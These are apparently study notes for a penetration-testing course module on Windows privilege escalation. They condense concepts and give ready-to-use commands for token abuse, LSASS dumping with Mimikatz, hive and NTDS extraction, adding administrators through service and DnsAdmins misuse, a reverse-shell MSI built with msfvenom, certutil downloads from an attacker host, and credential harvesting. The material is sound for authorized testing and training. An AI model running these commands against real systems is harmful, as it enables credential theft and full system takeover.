---
title: "Windows Privilege Escalation"
description: "CPTS field notes for HTB Academy module 26, Windows Privilege Escalation: condensed concepts, exact commands and a cheat sheet."
---

## Overview
Local privilege escalation on Windows: going from an initial foothold (standard user, service account, or low-priv shell) to Administrator or NT AUTHORITY\SYSTEM. Covers situational awareness, Windows privilege/token model, abusing specific privileges (SeImpersonate, SeBackup, SeDebug, SeTakeOwnership), powerful built-in groups (Backup Operators, DnsAdmins, Hyper-V Admins, Print Operators, Server Operators), UAC bypass, weak permissions (services, registry, unquoted paths), kernel exploits, credential hunting/pillaging, Citrix/restricted-desktop breakout, and legacy OS (Server 2008, Windows 7) considerations. Real-world scenarios: LSASS dump over RDP/jump box, VMDK/VHDX mounting for offline hash extraction, MSSQL xp_cmdshell + SeImpersonate + Potato exploit chain.

## Key Concepts
- Access tokens carry a user's SID, group SIDs, and privileges; services/processes impersonate tokens to act as other users.
- Built-in groups (Backup Operators, DnsAdmins, Hyper-V Admins, Print Operators, Server Operators, Account Operators) grant powerful rights beyond Administrators and are frequently overlooked.
- UAC is **not** a security boundary: it's a convenience feature; many documented bypasses exist (DLL search-order hijack, auto-elevating binaries).
- "Living off the land" (LOLBAS): abusing signed Microsoft binaries (certutil, rundll32, msiexec) already on the host for file transfer/execution, useful on locked-down/EDR-monitored hosts.
- Credential hunting spans far more than files: registry (AutoLogon, PuTTY sessions), browser-saved logins, password managers (.kdbx), clipboard, process command lines, cached RDP/session tools (mRemoteNG, SessionGopher).
- Always check for AlwaysInstallElevated, weak service/registry ACLs, unquoted service paths, and writable scheduled-task scripts: these are the "low hanging fruit."

## Tools & Commands
### Situational Awareness

```
whoami /priv                          # current privileges
whoami /groups                        # current group memberships
whoami /all
systeminfo
wmic qfe get Caption,Description,HotFixID,InstalledOn
Get-HotFix
wmic product get name                 # installed software (slow)
Get-ItemProperty HKLM:\Software\Microsoft\Windows\CurrentVersion\Uninstall\* | select DisplayName,DisplayVersion,InstallLocation
tasklist /svc
netstat -ano
ipconfig /all
arp -a
route print
Get-MpComputerStatus                  # Defender status
Get-AppLockerPolicy -Effective -Xml
Test-AppLockerPolicy -Policy (Get-AppLockerPolicy -Effective) -Path <file>
```

### Users / groups / policy

```
query user
net user
net user <name>
net localgroup
net localgroup administrators
net accounts                          # password policy
```

### Processes / pipes

```
.\PipeList.exe /accepteula
gci \\.\pipe\ | select Name
accesschk.exe -accepteula \\.\pipe\<name> -v
```

### SeImpersonate / JuicyPotato

```
JuicyPotato.exe -l 9999 -p c:\windows\system32\cmd.exe -a "/c <cmd>" -t *
PrintSpoofer.exe -i -c cmd            # Server 2019 / Win10 1809+ successor
```

### SeDebugPrivilege / LSASS dump

```
procdump.exe -ma lsass.exe lsass.dmp
mimikatz # sekurlsa::minidump lsass.dmp
mimikatz # sekurlsa::logonpasswords
```

### SeTakeOwnershipPrivilege

```
takeown /f C:\path\to\file
icacls C:\path\to\file /grant <user>:F
```

### Backup Operators (SeBackup/SeRestore)

```
reg save hklm\sam sam.bak
reg save hklm\system system.bak
diskshadow.exe                        # shadow copy to grab locked NTDS.dit
robocopy /B <src> <dst>               # bypasses ACLs with SeBackup
secretsdump.py -sam sam.bak -system system.bak LOCAL
secretsdump.py -ntds ntds.dit -system system.bak LOCAL
```

### Event Log Readers

```
wevtutil qe Security /rd:true /f:text | findstr /i "/user"
Get-WinEvent -LogName Security | ? {$_.Id -eq 4688}
```

### DnsAdmins

```
dnscmd.exe /config /serverlevelplugindll \\<attacker>\share\adduser.dll
sc.exe sdshow DNS
sc stop dns & sc start dns
reg delete "HKLM\SYSTEM\CurrentControlSet\Services\DNS\Parameters" /v ServerLevelPluginDll /f
```

### Print Operators (Capcom.sys / SeLoadDriverPrivilege)

```
reg add HKCU\System\CurrentControlSet\CAPCOM /f
ExploitCapcom.exe
```

### Server Operators

```
sc qc <service>
sc config <service> binPath= "cmd /c net localgroup Administrators <user> /add"
sc start <service>
```

### UAC bypass

```
[environment]::OSVersion.Version
# generate payload DLL matching UACMe technique, place in writable path, trigger auto-elevating binary
```

### Weak permissions

```
accesschk.exe -uwcqv "Authenticated Users" *      # services
accesschk.exe -kwqsu hklm\System\CurrentControlSet\services
wmic service get name,displayname,pathname,startmode  # unquoted paths
Get-CimInstance Win32_StartupCommand
```

### Credential hunting

```
findstr /SIM /C:"password" *.config *.xml *.txt
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"   # AutoLogon creds
reg query HKCU\Software\SimonTatham\PuTTY\Sessions
(Get-PSReadLineOption).HistorySavePath
cmdkey /list
.\SharpChrome.exe logins /unprotect
.\lazagne.exe all
Import-Module .\SessionGopher.ps1; Invoke-SessionGopher -Target <host>
netsh wlan show profile
netsh wlan show profile <name> key=clear
```

### AlwaysInstallElevated

```
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
msfvenom -p windows/shell_reverse_tcp lhost=<ip> lport=<port> -f msi > aie.msi
msiexec /i aie.msi /quiet /qn /norestart
```

### certutil (LOLBAS file transfer)

```
certutil.exe -urlcache -split -f http://<ip>/shell.bat shell.bat
certutil -encode file1 encodedfile
certutil -decode encodedfile file2
```

### Kernel exploit enumeration

```
Windows-Exploit-Suggester.py --update
Windows-Exploit-Suggester.py --database <db>.xls --systeminfo info.txt
Sherlock.ps1 ; Find-AllVulns
```

### Mount VMDK/VHDX for offline attack

```
guestmount -a disk.vmdk -i --ro /mnt/vmdk
guestmount --add disk.vhdx --ro /mnt/vhdx/ -m /dev/sda1
```

## Enumeration
Start broad then narrow: `whoami /priv` and `/groups` first (flag SeImpersonate, SeBackup, SeDebug, SeTakeOwnership, SeLoadDriver immediately), then patch level (`systeminfo`, `wmic qfe`), installed software, running services/processes bound to localhost ports, scheduled tasks, AlwaysInstallElevated, AppLocker/Defender status, and account/group membership against the powerful-groups list (Backup Operators, DnsAdmins, Hyper-V Administrators, Print Operators, Server Operators, Event Log Readers). Check `C:\Windows\Temp` and other world-writable directories for drop points. Use Seatbelt/winPEAS/PowerUp for automated sweeps but always verify manually: AV/EDR commonly flags these tools (e.g. LaZagne detected by most engines).

## Exploitation / Technique Walkthrough

### SeImpersonate / SeAssignPrimaryToken (Potato attacks)
Classic chain: MSSQL foothold via `xp_cmdshell` -> service account has SeImpersonatePrivilege -> JuicyPotato abuses COM/NTLM relay to coerce a SYSTEM token, spawning a SYSTEM process. On Server 2019/Win10 1809+, JuicyPotato is patched; use PrintSpoofer or RoguePotato instead (same end result).

### SeDebugPrivilege
Enabled via GPO on some hosts. Dump LSASS via procdump (`-ma lsass.exe`) and parse offline with Mimikatz `sekurlsa::minidump` + `sekurlsa::logonpasswords` to recover NTLM hashes/plaintext creds. Alternative: Task Manager "Create dump file" over RDP. A PoC technique abuses child-process token inheritance targeting `winlogon.exe`.

### SeTakeOwnershipPrivilege
WRITE_OWNER right lets you seize ownership of any object (even ones you have no read access to), then grant yourself access via `icacls`. Classic for grabbing protected files (credential stores, restricted shares). Always revert ownership/ACLs afterward and document the change for the client.

### Backup Operators
SeBackup + SeRestore bypass file ACLs entirely for read/write. Techniques:
- `reg save` SAM/SYSTEM hives, feed to `secretsdump.py -sam -system LOCAL`.
- On a DC: `diskshadow.exe` creates a VSS shadow copy exposing the locked `NTDS.dit`; extract via `Get-ADDBAccount` (DSInternals) or `secretsdump.py -ntds`.
- `Copy-FileSeBackupPrivilege` (via SeBackupPrivilegeCmdLets.dll) or built-in `robocopy /B` copy files normally inaccessible.

### DnsAdmins
On a DC, DNS service runs as SYSTEM. `dnscmd.exe /config /serverlevelplugindll` loads an arbitrary DLL (e.g. msfvenom-generated `adduser.dll` or mimilib.dll) into the DNS service process; `sc stop/start dns` triggers the load -> SYSTEM code exec, can add a user to Domain Admins. Check `sc.exe sdshow DNS` for service-control permission first. Clean up the registry key afterward.

### Hyper-V Administrators
Can clone/export running VMs including DCs: extract NTDS.dit from the clone with no detection on the source. Historical CVE-2018-0952/CVE-2019-0841 abused vmms.exe hard-link handling to restore file permissions (patched March 2020).

### Print Operators
SeLoadDriverPrivilege allows loading arbitrary (even unsigned) kernel drivers. Classic PoC: Capcom.sys (signed, vulnerable, allows arbitrary code exec in kernel context) loaded via a crafted `HKCU\System\CurrentControlSet\CAPCOM` registry key and `ExploitCapcom.exe`. Not exploitable since Windows 10 1803 (blocks HKCU-based driver registration).

### Server Operators
Can start/stop/reconfigure any local service. `sc config <service> binPath= "cmd /c net localgroup Administrators <user> /add"` then `sc start`: even if the service fails to start, the binPath command still runs, adding a local admin (often directly on a DC -> domain-reaching impact via `secretsdump.py -just-dc-user`).

### UAC Bypass
UAC Admin Approval Mode splits tokens into medium/high integrity; several GPO settings (`EnableLUA`, `ConsentPromptBehaviorAdmin`) control strictness. UACMe catalogs dozens of numbered bypass techniques keyed to OS build. Example: technique #54 abuses a DLL search-order flaw in 32-bit `SystemPropertiesAdvanced.exe` (missing `srrstr.dll`): drop a malicious DLL into a writable `WindowsApps`-type folder, then launch the auto-elevating binary from SysWOW64 to get an elevated shell without a UAC prompt.

### Weak Permissions
- **Service binary**: SharpUp `audit` or manual `icacls` finds a service executable writable by Everyone/Users: replace it, restart service.
- **Service config (SERVICE_ALL_ACCESS)**: `accesschk -uwcqv` finds a misconfigured service DACL (e.g. WindscribeService): `sc config binpath=` to run arbitrary command as the service's context (often LocalSystem). Real-world: CVE-2019-1322 (UsoSvc).
- **Unquoted service path**: search-order exploitation when a service path contains spaces and isn't quoted (rarely exploitable in practice, permissions on `C:\` usually block it).
- **Registry ACLs**: `accesschk` against `HKLM\...\services`: if writable, hijack `ImagePath` to point to your binary.
- **Autorun binaries**: `Get-CimInstance Win32_StartupCommand` finds modifiable startup executables.

### Kernel Exploits
Maintain a mental map of patch-to-CVE: MS08-067/MS17-010 (EternalBlue, usable locally via loopback if SMB is firewalled outbound), ALPC Task Scheduler 0-day, CVE-2021-36934 (HiveNightmare/SeriousSam, any-user-readable SAM via VSS shadow copy + `secretsdump.py -sam -system -security local`), CVE-2021-1675/34527 (PrintNightmare, `Invoke-Nightmare` adds a local admin), CVE-2020-0668 (arbitrary file move via Service Tracing `MaxFileSize`, chainable with Mozilla Maintenance Service binary swap for a SYSTEM Meterpreter session). Always cross-reference `wmic qfe`/`Get-Hotfix` output against KB numbers before attempting.

### Citrix / Restricted Desktop Breakout
Methodology: reach a Dialog Box (via Save/Open in Paint, Notepad, etc.) -> use the UNC-path trick (`\\ip\c$\users\...` or `\\attacker\share`) to bypass File Explorer path restrictions -> execute a binary from the dialog (right-click -> Open) to pop `cmd.exe` -> escalate using standard techniques (AlwaysInstallElevated, UAC bypass). SCF/.lnk abuse (IconFile UNC path) can also capture NTLMv2 hashes from other users browsing a share.

### Pillaging
Beyond local privesc: mine installed apps (mRemoteNG `confCons.xml` with hardcoded master password `mR3m`, decrypt via `mremoteng_decrypt.py`), steal IM/session cookies (Slack `d` cookie via Firefox `cookies.sqlite` or SharpChromium+DPAPI), monitor the clipboard (`Invoke-ClipboardLogger`), and attack backup systems (restic repositories, initialize/backup/restore workflow, VSS snapshot of locked files).

### Legacy OS
EOL systems (Server 2008/2003, Windows 7/XP) lack modern protections (Credential Guard, Device Guard, full AppLocker/Defender): expect them in healthcare, education, government, utilities. Use Sherlock or Windows-Exploit-Suggester (feed `systeminfo` output against the MS vulnerability DB) to shortlist missing-patch exploits; validate with Metasploit's local exploit suggester once you have a Meterpreter session. Example chains: MS10-092 Task Scheduler XML privesc (Server 2008, migrate to x64 process first), MS16-032 Secondary Logon Service PowerShell PoC (Windows 7).

## Privilege Escalation Notes
Priority check order on a fresh low-priv shell:
1. `whoami /priv` / `/groups`: any of SeImpersonate, SeBackup, SeDebug, SeTakeOwnership, SeLoadDriver, or powerful group membership is an instant path.
2. AlwaysInstallElevated registry keys (both HKCU and HKLM must be 0x1).
3. Service/registry/scheduled-task weak permissions (accesschk sweep).
4. Missing patches -> kernel exploit (check against Windows-Exploit-Suggester/Watson/WES-NG).
5. Credential hunting (configs, registry, saved sessions, clipboard, process command lines): often faster than exploit-hunting and yields reusable creds across the network.
6. If GUI/RDP access to a restricted desktop: dialog-box breakout before anything else.

## Cheat Sheet / Quick Reference
- `whoami /priv`, `/groups`, `/all`: first command on any shell.
- `systeminfo`, `wmic qfe`, `Get-HotFix`: patch level.
- AlwaysInstallElevated: `reg query HKCU\...\Installer /v AlwaysInstallElevated` + HKLM equivalent; exploit via `msfvenom -f msi` + `msiexec /quiet /qn`.
- JuicyPotato/PrintSpoofer for SeImpersonate; procdump+Mimikatz for SeDebug; takeown+icacls for SeTakeOwnership.
- `reg save hklm\sam` / `system` + `secretsdump.py LOCAL` for Backup Operators.
- `sc config <svc> binpath= "cmd /c net localgroup administrators <user> /add"` for writable service / Server Operators.
- `dnscmd.exe /config /serverlevelplugindll` for DnsAdmins.
- `accesschk.exe` is the single most useful tool for weak-permission hunting (services, registry, files, pipes).
- Credential hotspots: `Winlogon` AutoLogon keys, PuTTY session registry, PSReadLine history, mRemoteNG `confCons.xml`, browser saved logins, `netsh wlan show profile key=clear`.
- certutil for LOLBAS file transfer/encode/decode on locked-down hosts.
- Windows-Exploit-Suggester / Sherlock for legacy-OS kernel exploit shortlisting.

## Related HTB Machines / Labs
- Module's own skills-assessment targets (Part I: command injection -> credential discovery -> SYSTEM; Part II: Windows 10 gold-image review as a no-admin standard user).
- Server 2008 case-study target (MS10-092 Task Scheduler XML).
- Windows 7 case-study target (MS16-032 Secondary Logon).
- Potato-style HTB boxes (any MSSQL/xp_cmdshell foothold box) for SeImpersonate practice.

## Gotchas & Lessons Learned
- UAC is not a security boundary: don't report "bypassed UAC" alone as the vulnerability; the real finding is the underlying weak permission/DLL hijack/misconfiguration.
- JuicyPotato is patched on Server 2019/Win10 1809+; always have PrintSpoofer/RoguePotato as fallback.
- SharpChromium/SessionGopher/LaZagne are heavily signatured by AV/EDR: expect detections, have manual registry/file-based fallbacks ready.
- Chrome moved its cookie DB to `...\Default\Network\Cookies`; older tools hardcoded to `...\Default\Cookies` will error: copy the file to the expected path.
- Print Operators' Capcom.sys driver trick stopped working on Windows 10 1803+ (no more HKCU driver registration).
- Always revert destructive actions (takeown/icacls ownership changes, registry key additions for DnsAdmins/Print Operators) and document them for the client.
- Legacy/EOL systems need business-context discussion with the client before recommending blanket "upgrade/decommission": mission-critical, vendor-unsupported software (medical, POS, SCADA) often can't move quickly; suggest compensating controls (segmentation) instead.
- Unquoted service path is a popular interview/exam topic but rarely exploitable in real engagements due to default `C:\` ACLs.
